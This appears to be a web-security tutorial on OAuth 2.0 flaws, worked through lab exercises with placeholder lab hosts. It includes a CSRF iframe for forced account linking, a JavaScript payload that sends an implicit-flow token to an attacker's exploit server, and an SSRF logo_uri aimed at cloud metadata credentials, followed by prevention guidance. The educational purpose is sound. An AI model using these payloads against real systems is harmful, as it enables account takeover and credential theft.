---
title: "OAuth 2.0 Attack Surface: CSRF, Redirects, and Token Leaks"
description: "Common OAuth 2.0 implementation mistakes, from missing state to redirect_uri abuse, and how attackers turn them into account takeover."
category: "web-application"
date: 2026-03-05
tags: ["oauth", "authentication", "redirect"]
featured: false
draft: false
---

OAuth delegates authentication and authorization to a separate service, which makes it easy to integrate and easy to get subtly wrong. The protocol is sound; the bugs live in the small implementation decisions around redirect handling, state, and token validation.

## Overview

OAuth defines four roles: the resource owner (the user), the client application, the authorization server, and the resource server. The two flows most relevant here are the authorization code flow, where a short-lived code is exchanged on the back channel, and the implicit flow, where the access token is returned directly in the URL fragment.

Every parameter is a trust boundary. `client_id` identifies the application, `redirect_uri` says where the result goes, `response_type` selects the flow, `scope` requests access, and `state` is supposed to bind the callback to the user's session. When any of these is handled loosely, a malicious site can obtain a victim's code or token, or attach an identity of its choosing.

## How it works

The typical flow begins with a browser redirect to the authorization server. The server authenticates the user, asks for consent, and redirects back to the client with a code or token. The client then exchanges the code or validates the token and creates its own session.

Most OAuth attacks do not break cryptography. They abuse the fact that browsers follow redirects, that authorization servers remember existing sessions, and that clients sometimes trust profile data delivered through the front channel.

## Walkthrough

**Implicit flow identity tampering.** The client received an email address alongside the access token, then POSTed both to its own `/authenticate` endpoint to establish a session. The mistake was trusting the email field. Intercepting the request and replacing it with the victim's address logged the attacker in as that user, because the server never checked that the token belonged to the claimed identity. Identity must come from a validated token or a direct userinfo call, never from a client-supplied profile field.

**Forced profile linking.** The account page offered "Attach a social profile", sending the user through an authorization request whose `redirect_uri` was `/oauth-linking`. That callback accepted a `code` with no `state` parameter. The attacker completed the flow with their own social account, intercepted `GET /oauth-linking?code=$CODE`, and dropped it before the client could consume the code — leaving it valid. The attacker then delivered an iframe pointing at the same URL to the victim:

```html
<iframe src="https://LAB-ID.web-security-academy.net/oauth-linking?code=$CODE"></iframe>
```

The victim's browser completed the linking step using the attacker's social identity. From then on, "Log in with social media" signed the attacker in as the victim. A `state` value would have tied the callback to the attacker's own session and stopped the cross-site completion.

**Account hijacking via redirect_uri.** The authorization server accepted arbitrary values in `redirect_uri`. Changing it to the exploit server produced a redirect containing `code=$CODE`, which appeared in the access log. The attacker then framed the authorization URL for the victim; because the victim still had an active session at the authorization server, a fresh code was issued without prompting, delivered to the attacker's server. Visiting `/oauth-callback?code=$CODE` on the client completed the flow and logged the attacker in as the victim. Redirect URIs must be matched exactly against a registered allowlist.

**Token theft via an open redirect.** A stricter server validated the redirect host but failed to normalize the path. Appending `/../post?postId=1` to the allowed callback passed validation and landed on a blog post, with the implicit-flow token in the fragment. The site also exposed an open redirect at `/post/next?path=`, which could forward to an external domain. Chaining the two sent the fragment to the attacker:

```html
<script>
  if (!document.location.hash) {
    window.location = 'https://OAUTH-ID.web-security-academy.net/auth?client_id=$CLIENT_ID&redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://EXPLOIT-ID.web-security-academy.net/exploit/&response_type=token&nonce=$NONCE&scope=openid%20profile%20email';
  } else {
    window.location = '/?' + document.location.hash.substr(1);
  }
</script>
```

The second branch copied the access token from the fragment into the query string, where it was logged. The stolen token then worked against the `/me` endpoint with `Authorization: Bearer $ACCESS_TOKEN`, exposing the victim's profile and API key.

**SSRF via dynamic client registration.** The OpenID configuration advertised an unauthenticated `/reg` endpoint. Anyone could register a client with arbitrary `redirect_uris` and a `logo_uri`. The consent page fetched `/client/$CLIENT_ID/logo` server-side, so setting `logo_uri` to `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/` made the authorization server request cloud metadata. The response was returned as the "logo", exposing credentials that should be treated as `<REDACTED>`.

## Detection and prevention

- Validate `redirect_uri` with exact matching, after canonicalizing the path; reject traversal, encoded separators, and wildcards.
- Require `state` on every authorization request, bind it to the user's session, and make it single-use.
- Prefer the authorization code flow with PKCE; avoid the implicit flow, which exposes tokens to browser history and fragments.
- Treat codes and tokens as single-use and short-lived, and bind them to the client and redirect URI.
- Never trust identity fields delivered through the browser; resolve the user from a validated token or the userinfo endpoint.
- Require re-authentication or explicit confirmation before linking a social identity to an existing account.
- Protect dynamic registration endpoints and validate outbound fetches such as logo URLs; block link-local and metadata addresses at the network layer.
- Log code reuse, unexpected redirect targets, and anomalous authorization requests.

## Key takeaways

OAuth failures are usually trust failures: the client trusts the front channel, the authorization server trusts a redirect it should have rejected, or the browser leaks a token through a URL. Strong redirect validation, meaningful `state`, validated tokens, and a narrow registration surface close most of the gap.
